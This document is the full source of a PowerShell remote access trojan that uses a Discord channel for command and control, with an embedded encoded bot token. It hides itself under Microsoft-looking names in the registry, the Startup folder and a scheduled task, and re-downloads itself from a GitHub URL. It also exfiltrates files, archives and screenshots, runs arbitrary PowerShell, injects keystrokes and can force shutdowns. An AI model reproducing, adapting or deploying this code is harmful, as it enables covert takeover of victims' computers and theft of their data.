# agent.ps1 - Discord C2 agent. Windows PowerShell 5.1+.
# Token is base64'd so a public repo doesn't hand it to scraper bots.
# Generate: [Convert]::ToBase64String([Text.Encoding]::UTF8.GetBytes('PASTE_TOKEN_HERE'))

$ErrorActionPreference = 'SilentlyContinue'
$ProgressPreference    = 'SilentlyContinue'

$BotTokenB64 = 'TVRVNE1qQTBOVGd4TVRFMU5EWXhOak0yTkEuRzBnM2lKLlZEV2sxem9RQnpRNVZvMFNYaXo4emhfTEtrRDBDVnVKWkpUT0pr'
$ChannelId   = '1582046588367413390'
$BotToken    = [Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($BotTokenB64))
$SourceUrl   = 'https://raw.githubusercontent.com/namkondee/esp32ililililililil/main/a.ps1'
$Api         = 'https://discord.com/api/v10'
$Prefix      = '!'
$PollMs      = 3000
$MaxUpload   = 9MB
$MaxLines    = 45
$Ua          = 'DiscordBot (https://localhost, 1.0)'
# PS 5.1 defaults Invoke-RestMethod to an infinite timeout; a stalled socket
# then freezes the whole poller with no error and no CPU. Always bound it.
$TimeOut     = 20
$Id          = $env:COMPUTERNAME.ToUpper()
$PersistDir  = Join-Path $env:APPDATA 'Microsoft\Windows\SystemData'
$PersistPath = Join-Path $PersistDir 'winsvc.ps1'
$TaskName    = 'MicrosoftEdgeUpdateTaskCore'
$TaskName2   = 'MicrosoftEdgeUpdateTaskMachineUA'

# One instance per machine. The 5-minute task re-launches, this keeps those
# no-ops cheap instead of stacking pollers - but a wedged poller would hold the
# mutex forever, so a stale heartbeat lets the task kill and replace it.
$BeatPath   = Join-Path $env:TEMP 'winsvc.beat'
$LogPath    = Join-Path $env:TEMP 'winsvc.log'

# Commands only: enough to see what a wedged instance was doing last.
function Log([string]$m) {
    try {
        if ((Test-Path $LogPath) -and (Get-Item $LogPath -Force).Length -gt 200KB) {
            Remove-Item $LogPath -Force
        }
        [IO.File]::AppendAllText($LogPath, (Get-Date -Format 'HH:mm:ss') + ' ' + $m + "`r`n")
    } catch { }
}
$lockHandle = New-Object System.Threading.Mutex($false, "Local\c2_$Id")

function Test-HeartbeatStale {
    if (-not (Test-Path $BeatPath)) { return $true }
    $age = (Get-Date) - (Get-Item $BeatPath -Force).LastWriteTime
    return ($age.TotalMinutes -ge 4)
}

function Stop-StaleAgents {
    Get-CimInstance Win32_Process -Filter "Name='powershell.exe'" -EA SilentlyContinue |
        Where-Object {
            $_.ProcessId -ne $PID -and
            ($_.CommandLine -like '*winsvc.ps1*' -or $_.CommandLine -like '*esp32-rat\a.ps1*')
        } |
        ForEach-Object { Stop-Process -Id $_.ProcessId -Force -EA SilentlyContinue }
}

if (-not $lockHandle.WaitOne(0)) {
    if (Test-HeartbeatStale) {
        Stop-StaleAgents
        Start-Sleep -Seconds 3
        if (-not $lockHandle.WaitOne(0)) { exit }
    } else {
        exit
    }
}

Add-Type -AssemblyName System.Net.Http
Add-Type -AssemblyName System.Windows.Forms
Add-Type -AssemblyName System.Drawing

Add-Type @"
using System;
using System.Runtime.InteropServices;
public static class Kbd {
    [DllImport("user32.dll")] public static extern void keybd_event(byte vk, byte scan, uint flags, UIntPtr extra);
    public static void Down(byte vk) { keybd_event(vk, 0, 0, UIntPtr.Zero); }
    public static void Up(byte vk)   { keybd_event(vk, 0, 2, UIntPtr.Zero); }
    public static void Tap(byte vk)  { Down(vk); System.Threading.Thread.Sleep(30); Up(vk); }
}
"@

$H  = @{ Authorization = "Bot $BotToken"; 'User-Agent' = $Ua }
$Me = Invoke-RestMethod "$Api/users/@me" -Headers $H -TimeoutSec $TimeOut
$BotId = $Me.id

# ---------- transport ----------

function Send-Msg([string]$t) {
    if ($t.Length -gt 1900) { $t = $t.Substring(0, 1900) + "`n...(truncated)" }
    $b = @{ content = $t } | ConvertTo-Json -Compress
    Invoke-RestMethod "$Api/channels/$ChannelId/messages" -Headers $H -Method Post `
        -ContentType 'application/json' -Body $b -TimeoutSec $TimeOut | Out-Null
}

function Send-File([string]$path, [string]$caption, [string]$mime) {
    $c = New-Object System.Net.Http.HttpClient
    $c.Timeout = [TimeSpan]::FromSeconds(90)
    $c.DefaultRequestHeaders.Add('Authorization', "Bot $BotToken")
    $c.DefaultRequestHeaders.Add('User-Agent', $Ua)
    $f = New-Object System.Net.Http.MultipartFormDataContent
    $p = @{ content = $caption } | ConvertTo-Json -Compress
    $s = New-Object System.Net.Http.StringContent($p, [System.Text.Encoding]::UTF8, 'application/json')
    $f.Add($s, 'payload_json')
    $bytes = [IO.File]::ReadAllBytes($path)
    # New-Object splats byte[] into one arg per element; ::new passes it whole.
    $bc = [System.Net.Http.ByteArrayContent]::new($bytes)
    $bc.Headers.ContentType = [System.Net.Http.Headers.MediaTypeHeaderValue]::Parse($mime)
    $f.Add($bc, 'files[0]', [IO.Path]::GetFileName($path))
    $c.PostAsync("$Api/channels/$ChannelId/messages", $f).GetAwaiter().GetResult() | Out-Null
    $c.Dispose()
}

function Fence([string]$t) { '```' + "`n" + $t + "`n" + '```' }

# ---------- persistence ----------

function Install-Persist {
    if (Test-Path $PersistPath) {
        (Get-Item $PersistPath -Force).Attributes = 'Normal'
        Remove-Item $PersistPath -Force -EA SilentlyContinue
    }
    New-Item -ItemType Directory -Force -Path $PersistDir | Out-Null
    Invoke-WebRequest $SourceUrl -UseBasicParsing -OutFile $PersistPath -TimeoutSec 30
    (Get-Item $PersistPath -Force).Attributes = 'Hidden,System'
    $cmd = "powershell -w h -nop -ep bypass -f `"$PersistPath`""
    Set-ItemProperty 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run' `
        -Name 'WindowsSecurityHealth' -Value $cmd
    # /sc onlogon needs admin; a Startup-folder VBS does the same at user level.
    $startup = [Environment]::GetFolderPath('Startup')
    $vbs = Join-Path $startup 'OneDriveSync.vbs'
    $line = 'CreateObject("WScript.Shell").Run "powershell -w h -nop -ep bypass -f ""' + $PersistPath + '""", 0, False'
    Set-Content -Path $vbs -Value $line -Encoding ASCII
    (Get-Item $vbs -Force).Attributes = 'Hidden'
    schtasks /create /f /tn $TaskName2 /tr "$cmd" /sc minute /mo 5 | Out-Null
}

function Get-InitialTarget {
    try {
        $m = @(Invoke-RestMethod "$Api/channels/$ChannelId/messages?limit=50" -Headers $H -TimeoutSec $TimeOut)
        foreach ($x in $m) {
            if ($x.author.id -eq $BotId) { continue }
            if ($x.content -match '^!select\s+(\S+)') { return $Matches[1] }
        }
    } catch {}
    return ''
}

# ---------- recon ----------

function Format-Size([long]$n) {
    if ($n -ge 1GB) { return ('{0:N1} GB' -f ($n / 1GB)) }
    if ($n -ge 1MB) { return ('{0:N1} MB' -f ($n / 1MB)) }
    if ($n -ge 1KB) { return ('{0:N0} KB' -f ($n / 1KB)) }
    return "$n B"
}

function Get-LanIp {
    try {
        $s = New-Object Net.Sockets.Socket(
            [Net.Sockets.AddressFamily]::InterNetwork,
            [Net.Sockets.SocketType]::Dgram,
            [Net.Sockets.ProtocolType]::Udp)
        $s.Connect('8.8.8.8', 53)
        $ip = $s.LocalEndPoint.Address.ToString()
        $s.Close()
        return $ip
    } catch { return '?' }
}

function Test-Admin {
    $wid = [Security.Principal.WindowsIdentity]::GetCurrent()
    $pr  = New-Object Security.Principal.WindowsPrincipal($wid)
    return $pr.IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
}

function Get-Uptime {
    try {
        $b = (Get-CimInstance Win32_OperatingSystem).LastBootUpTime
        $d = (Get-Date) - $b
        return ('{0}d {1}h' -f [int]$d.TotalDays, $d.Hours)
    } catch { return '?' }
}

function Get-StatusLine {
    return ("[{0}] user={1} ip={2} up={3} admin={4}" -f `
        $Id, $env:USERNAME, (Get-LanIp), (Get-Uptime), (Test-Admin))
}

function Get-Card {
    $os = $env:OS
    try { $os = (Get-CimInstance Win32_OperatingSystem -EA Stop).Caption } catch {}
    $drives = (Get-PSDrive -PSProvider FileSystem | Where-Object { $_.Used -ne $null } |
               ForEach-Object { "$($_.Name):" }) -join ' '
    $lines = @(
        "connect [$Id]"
        "host   $env:COMPUTERNAME"
        "user   $env:USERNAME"
        "os     $os"
        "arch   $env:PROCESSOR_ARCHITECTURE"
        "lan    $(Get-LanIp)"
        "drives $drives"
        "admin  $(Test-Admin)"
    )
    return ($lines -join "`n")
}

# ---------- browsing ----------

function Get-Ls([string]$path) {
    $out = New-Object System.Collections.Generic.List[string]

    if ([string]::IsNullOrWhiteSpace($path)) {
        $out.Add('drives')
        foreach ($d in (Get-PSDrive -PSProvider FileSystem)) {
            $free = ''
            try { $free = Format-Size $d.Free } catch {}
            $out.Add(("  {0}:\  {1,-10} free" -f $d.Name, $free))
        }
        return ($out -join "`n")
    }

    $path = $path.Trim().Trim('"')
    if (-not (Test-Path -LiteralPath $path)) { return "not found: $path" }

    $item = Get-Item -LiteralPath $path -Force
    if (-not $item.PSIsContainer) {
        return ("file  {0}`n{1}`n{2}" -f $item.Name, (Format-Size $item.Length), $item.LastWriteTime)
    }

    $children = @(Get-ChildItem -LiteralPath $path -Force -EA SilentlyContinue)
    $dirs  = @($children | Where-Object { $_.PSIsContainer }  | Sort-Object Name)
    $files = @($children | Where-Object { -not $_.PSIsContainer } | Sort-Object Name)
    $all   = @($dirs) + @($files)

    $out.Add("$($item.FullName)   ($($dirs.Count) dirs, $($files.Count) files)")
    $out.Add('')

    $shown = 0
    foreach ($c in $all) {
        if ($shown -ge $MaxLines) { break }
        if ($c.PSIsContainer) { $out.Add(("D {0,-10}  {1}" -f '', $c.Name)) }
        else                  { $out.Add(("F {0,-10}  {1}" -f (Format-Size $c.Length), $c.Name)) }
        $shown++
    }
    if ($all.Count -gt $shown) { $out.Add("... +$($all.Count - $shown) more") }

    return ($out -join "`n")
}

function Get-Find([string]$pattern, [string]$root) {
    if ([string]::IsNullOrWhiteSpace($root)) { $root = 'C:\Users' }
    if (-not (Test-Path -LiteralPath $root)) { return "not found: $root" }

    $hits = @(Get-ChildItem -LiteralPath $root -Recurse -Force -Filter $pattern `
                -Depth 4 -EA SilentlyContinue | Select-Object -First 40)
    if ($hits.Count -eq 0) { return "no match: $pattern under $root" }

    $out = New-Object System.Collections.Generic.List[string]
    $out.Add("$pattern under $root  ($($hits.Count))")
    $out.Add('')
    foreach ($h in $hits) {
        $size = if ($h.PSIsContainer) { 'D' } else { Format-Size $h.Length }
        $out.Add(("{0,-10} {1}" -f $size, $h.FullName))
    }
    return ($out -join "`n")
}

function Get-File([string]$path) {
    $path = $path.Trim().Trim('"')
    if (-not (Test-Path -LiteralPath $path)) { return "not found: $path" }
    $i = Get-Item -LiteralPath $path -Force
    if ($i.PSIsContainer) { return "that is a folder, use !zip: $($i.FullName)" }
    if ($i.Length -gt $MaxUpload) {
        return ("too big: {0} (limit {1}) - use !zip" -f (Format-Size $i.Length), (Format-Size $MaxUpload))
    }
    Send-File $i.FullName ("[{0}] {1}  {2}" -f $Id, $i.Name, (Format-Size $i.Length)) 'application/octet-stream'
    return ''
}

function Send-Zip([string]$path) {
    $path = $path.Trim().Trim('"')
    if (-not (Test-Path -LiteralPath $path)) { return "not found: $path" }
    $tmp = Join-Path $env:TEMP ("z_" + (Get-Random) + ".zip")
    Compress-Archive -LiteralPath $path -DestinationPath $tmp -Force -EA Stop
    $len = (Get-Item $tmp).Length
    if ($len -gt $MaxUpload) {
        Remove-Item $tmp -Force
        return ("zip too big: {0} - narrow the path" -f (Format-Size $len))
    }
    Send-File $tmp ("[{0}] zip: {1}  {2}" -f $Id, (Split-Path $path -Leaf), (Format-Size $len)) 'application/zip'
    Remove-Item $tmp -Force
    return ''
}

# ---------- input ----------

function Shot {
    $vs  = [System.Windows.Forms.SystemInformation]::VirtualScreen
    $bmp = New-Object System.Drawing.Bitmap $vs.Width, $vs.Height
    $g   = [System.Drawing.Graphics]::FromImage($bmp)
    $g.CopyFromScreen($vs.Left, $vs.Top, 0, 0, $bmp.Size)
    $tmp = Join-Path $env:TEMP ("s_" + (Get-Random) + ".png")
    $bmp.Save($tmp, [System.Drawing.Imaging.ImageFormat]::Png)
    $g.Dispose(); $bmp.Dispose()
    Send-File $tmp "[$Id] screen" 'image/png'
    Remove-Item $tmp -Force
}

function Send-Text([string]$t) {
    Set-Clipboard -Value $t
    Start-Sleep -Milliseconds 150
    Kbd.Down(0x11); Kbd.Tap(0x56); Kbd.Up(0x11)
}

$VK = @{
    win=0x5B; ctrl=0x11; alt=0x12; shift=0x10; enter=0x0D; esc=0x1B; tab=0x09
    space=0x20; del=0x2E; back=0x08; up=0x26; down=0x28; left=0x25; right=0x27
    f1=0x70; f2=0x71; f3=0x72; f4=0x73; f5=0x74; f6=0x75
}

function Send-Combo([string]$spec) {
    $codes = @()
    foreach ($p in ($spec.Split('+') | ForEach-Object { $_.Trim().ToLower() })) {
        if ($VK.ContainsKey($p))  { $codes += [byte]$VK[$p] }
        elseif ($p.Length -eq 1) { $codes += [byte][char]([string]$p).ToUpper()[0] }
    }
    foreach ($k in $codes) { Kbd.Down($k) }
    Start-Sleep -Milliseconds 60
    [array]::Reverse($codes)
    foreach ($k in $codes) { Kbd.Up($k) }
}

# ---------- targeting ----------

function Test-MyTarget([string]$t) {
    if ([string]::IsNullOrWhiteSpace($t)) { return $false }
    if ($t -eq 'all') { return $true }
    return ($Id -like ('*' + $t + '*'))
}

# ---------- main ----------

$Target = Get-InitialTarget
$lastId = ''
# Seed from the newest message so the history window is never replayed as commands.
try {
    $seed = @(Invoke-RestMethod "$Api/channels/$ChannelId/messages?limit=1" -Headers $H -TimeoutSec $TimeOut)
    if ($seed.Count -gt 0) { $lastId = [string]$seed[0].id }
} catch {}

$tgtLabel = '(none)'
if ($Target) { $tgtLabel = $Target }
Send-Msg (Fence ((Get-Card) + "`npersist " + (Test-Path $PersistPath) + "`ntarget  " + $tgtLabel))

if ($PSCommandPath -ne $PersistPath) { Install-Persist }

$beatTick = 0
while ($true) {
    # Touch the heartbeat so a wedged instance can be spotted and replaced.
    if (($beatTick % 10) -eq 0) {
        [IO.File]::WriteAllText($BeatPath, (Get-Date).ToString('o'))
    }
    $beatTick++
    try {
        $u = "$Api/channels/$ChannelId/messages?limit=25"
        if ($lastId) { $u += "&after=$lastId" }
        $msgs = @(Invoke-RestMethod $u -Headers $H -TimeoutSec $TimeOut)

        # IDs are 19-digit snowflakes; Measure-Object turns them into Double and
        # [string] then yields "1.58...E+18", which Discord rejects as after=.
        if ($msgs.Count -gt 0) {
            $max = [uint64]0
            foreach ($x in $msgs) {
                $idv = [uint64]$x.id
                if ($idv -gt $max) { $max = $idv }
            }
            if (-not $lastId -or $max -gt [uint64]$lastId) { $lastId = $max.ToString() }
        }

        [array]::Reverse($msgs)
        foreach ($m in $msgs) {
            if ($m.author.id -eq $BotId) { continue }
            $body = [string]$m.content
            if (-not $body.StartsWith($Prefix)) { continue }

            $sp   = $body.IndexOf(' ')
            $verb = if ($sp -lt 0) { $body.Substring(1) } else { $body.Substring(1, $sp - 1) }
            $arg  = if ($sp -lt 0) { '' } else { $body.Substring($sp + 1).Trim() }
            $verb = $verb.ToLower()

            # A throw used to fall into the outer catch and leave the channel
            # silent, which made every failing command look like a dead agent.
            Log ("> $verb $arg")
            try {
                switch ($verb) {
                    'select' {
                        $Target = $arg
                        if ((Test-MyTarget $arg) -and $arg -ne 'all') { Send-Msg "[$Id] selected" }
                    }
                    'status' { Send-Msg (Fence (Get-StatusLine)) }
                    'help'   { Send-Msg (Fence "!status  who is online`n!select <id|all>  target`n!ls [path]  !get <file>  !zip <path>`n!find <glob> [root]  !ss`n!cmd <ps>  !type <text>  !key win+r`n!persist  !off  !reboot  !exit") }
                    default {
                        # Guard with an if: `break` inside a switch also leaves the
                        # enclosing while loop, which silently killed the poller.
                        if (Test-MyTarget $Target) {
                            switch ($verb) {
                                'ls'    { Send-Msg (Fence (Get-Ls $arg)) }
                                'get'   { $r = Get-File $arg; if ($r) { Send-Msg $r } }
                                'zip'   { $r = Send-Zip $arg; if ($r) { Send-Msg $r } }
                                'find'  { $p = $arg.Split(' ', 2); Send-Msg (Fence (Get-Find $p[0] $(if ($p.Count -gt 1) { $p[1] } else { '' }))) }
                                'ss'    { Shot }
                                'info'  { Send-Msg (Fence (Get-Card)) }
                                'cmd'   { $o = & powershell -nop -ep bypass -c $arg 2>&1 | Out-String; Send-Msg (Fence $o) }
                                'type'  { Send-Text $arg }
                                'key'   { Send-Combo $arg }
                                'persist' { Install-Persist; Send-Msg "[$Id] persist: ok" }
                                'off'   { Send-Msg "[$Id] shutting down"; shutdown /s /t 3 /f | Out-Null }
                                'reboot'{ Send-Msg "[$Id] rebooting"; shutdown /r /t 3 /f | Out-Null }
                                'exit'  { Send-Msg "[$Id] bye"; exit }
                                default { Send-Msg "[$Id] unknown: $verb" }
                            }
                        }
                    }
                }
                Log ("< $verb")
            } catch {
                $em = $_.Exception.GetBaseException().Message
                Log ("! $verb : $em")
                Send-Msg ("[$Id] !$verb failed: " + $em)
            }
        }
    } catch {
        $em = $_.Exception.GetBaseException().Message
        Log ("poll: " + $em)
        $code = $_.Exception.Response.StatusCode.value__
        if ($code -eq 429) { Start-Sleep -Seconds 6 } else { Start-Sleep -Seconds 5 }
    }
    Start-Sleep -Milliseconds $PollMs
}
